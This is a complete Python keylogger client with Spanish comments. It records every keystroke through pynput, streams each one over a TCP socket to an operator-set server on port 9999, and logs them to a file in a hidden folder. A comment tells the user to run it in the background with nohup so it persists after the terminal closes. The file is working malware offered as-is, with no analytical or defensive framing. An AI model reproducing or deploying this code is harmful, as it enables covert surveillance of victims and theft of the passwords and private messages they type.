#ejecutar en background, para que no se cierre al cerrar la terminal
#nohup python3 clientFinal.py &
import socket
import os
from pynput.keyboard import Listener

SERVER_IP = 'your_ip'
SERVER_PORT = 9999

# Crear carpeta oculta
folder_name = ".carpeta_oculta"
if not os.path.exists(folder_name):
    os.makedirs(folder_name)

file_path = os.path.join(folder_name, "archivo.txt")

# Conexión
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.connect((SERVER_IP, SERVER_PORT))

def log_keylogger(key):
    try:
        data = str(key)

        # Enviar al servidor
        sock.send(data.encode('utf-8'))

        # Guardar localmente
        with open(file_path, "a") as f:
            f.write(data + "\n")

    except Exception as e:
        print(f"Error: {e}")

with Listener(on_press=log_keylogger) as listener:
    listener.join()

sock.close()